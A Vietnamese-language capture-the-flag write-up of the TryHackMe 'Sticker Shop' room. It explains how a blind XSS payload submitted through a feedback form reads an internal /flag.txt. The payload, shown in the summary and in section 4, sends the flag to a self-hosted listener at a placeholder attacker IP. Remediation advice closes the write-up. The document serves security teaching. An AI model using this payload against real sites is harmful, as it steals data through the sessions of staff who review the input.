# 🏷️ The Sticker Shop — TryHackMe Write-up

> **Chủ đề:** Blind Cross-Site Scripting (XSS) · Data Exfiltration
> **Độ khó:** Easy
> **Nền tảng:** [TryHackMe](https://tryhackme.com/)
> **Tác giả write-up:** wduwdu
> **Ngày:** 19/12/2026

---

## 📌 Tóm tắt (TL;DR)

Trang có một form **feedback** mà nội dung sẽ được **nhân viên (staff/bot) xem lại** → điểm vào cho **Blind XSS**. Flag nằm ở `/flag.txt` nhưng truy cập trực tiếp trả **401 Unauthorized** — chỉ nội bộ đọc được.

Giải pháp: submit một `<script>` để **khi staff mở feedback**, trình duyệt của họ (có quyền nội bộ) tự `fetch` `/flag.txt` rồi **gửi nội dung về server của mình**.

```html
<script>
fetch('http://127.0.0.1:8080/flag.txt')
  .then(r => r.text())
  .then(data => fetch('http://<ATTACKER_IP>:<PORT>/?flag=' + encodeURIComponent(data)));
</script>
```

---

## 🗺️ Mục lục

1. [Reconnaissance](#1--reconnaissance)
2. [Điểm vào: feedback được staff xem](#2--điểm-vào-feedback-được-staff-xem)
3. [Dựng listener để nhận flag](#3--dựng-listener-để-nhận-flag)
4. [Payload Blind XSS](#4--payload-blind-xss)
5. [Lấy Flag](#5--lấy-flag)
6. [Bài học & Cách phòng chống](#6--bài-học--cách-phòng-chống)

---

## 1. 🔍 Reconnaissance

`nmap` + `dirsearch` cho thấy mục tiêu đáng chú ý duy nhất là endpoint **`/flag.txt`**. Nhưng truy cập trực tiếp bị chặn:

![401 Unauthorized](images/stickershop-02-401.png)

```text
401 Unauthorized
```

→ Flag chỉ đọc được từ **nội bộ** (hoặc với quyền của staff), không phải từ ta.

---

## 2. 🎯 Điểm vào: feedback được staff xem

Giao diện có chức năng **`/submit_feedback`** — gửi phản hồi khách hàng:

![Feedback form](images/stickershop-01-feedback.png)

Sau khi submit, thông báo:

```text
Thanks for your feedback! It will be evaluated shortly by our staff
```

→ Nội dung feedback sẽ được **một staff (bot) mở xem**. Nếu feedback không được sanitize, JS của ta sẽ **chạy trong trình duyệt của staff** → **Blind XSS**. Và vì staff ở nội bộ, họ **đọc được `/flag.txt`** mà ta thì không.

---

## 3. 🖥️ Dựng listener để nhận flag

Ý tưởng: XSS chạy ở phía staff → fetch `/flag.txt` → gửi nội dung về server của ta.

> ⚠️ Server mục tiêu **chặn kết nối ra internet**, nên **không dùng được webhook.site** hay dịch vụ ngoài. Phải **tự host listener** trong mạng lab (trên máy attack, dùng IP AttackBox/VPN):

```bash
python3 -m http.server 4444
# theo dõi request GET kèm ?flag=... trong log
```

---

## 4. 💣 Payload Blind XSS

Submit đoạn script sau vào ô feedback:

```html
<script>
fetch('http://127.0.0.1:8080/flag.txt')
  .then(response => response.text())
  .then(data => {
    fetch('http://<ATTACKER_IP>:4444/?flag=' + encodeURIComponent(data));
  });
</script>
```

Giải thích:
- `fetch('http://127.0.0.1:8080/flag.txt')` — chạy **từ trình duyệt staff**, tức từ **localhost nội bộ**, nên qua được lớp chặn 401.
- `.then(r => r.text())` — lấy nội dung flag.
- `fetch('http://<ATTACKER_IP>:4444/?flag=...')` — **exfil** flag về listener của ta (encode để an toàn URL).

---

## 5. 🚩 Lấy Flag

Khi staff mở feedback, script chạy và listener nhận được request chứa flag:

```text
GET /?flag=THM%7B****************%7D
```

Giải mã URL → flag:

```text
THM{****************}
```

> 🎉 Hoàn thành: dùng Blind XSS để mượn quyền nội bộ của staff, đọc `/flag.txt` và exfil về server tự host.

---

## 6. 🛡️ Bài học & Cách phòng chống

### Về kỹ thuật khai thác
- Chỗ nào **input của người dùng được một người/bot khác xem lại** (feedback, support ticket, admin panel, log viewer) đều là ứng viên **Blind XSS**.
- Tài nguyên "chỉ nội bộ" (401 với ta) có thể đọc được bằng cách **chạy code trong ngữ cảnh của nạn nhân nội bộ**.
- Khi target **không ra được internet**, tự host listener (`python3 -m http.server`) trong cùng mạng (VPN/AttackBox); không phụ thuộc webhook ngoài.
- `encodeURIComponent` để flag có ký tự đặc biệt (`{`, `}`) không làm hỏng URL exfil.

### Về phía phòng thủ (Remediation)
- **Output encoding / sanitize** mọi dữ liệu người dùng trước khi render (đặc biệt chỗ staff xem); dùng thư viện như DOMPurify.
- Đặt **Content-Security-Policy** chặn inline script và domain ngoài → vô hiệu hóa exfil.
- Không để flow nội bộ tin tưởng tuyệt đối localhost; thêm xác thực thực sự cho `/flag.txt`.
- Cô lập trình duyệt review của staff (không có quyền truy cập tài nguyên nhạy cảm).

---

<div align="center">

**— Hết write-up —**

*Made with ☕ by wduwdu*

</div>
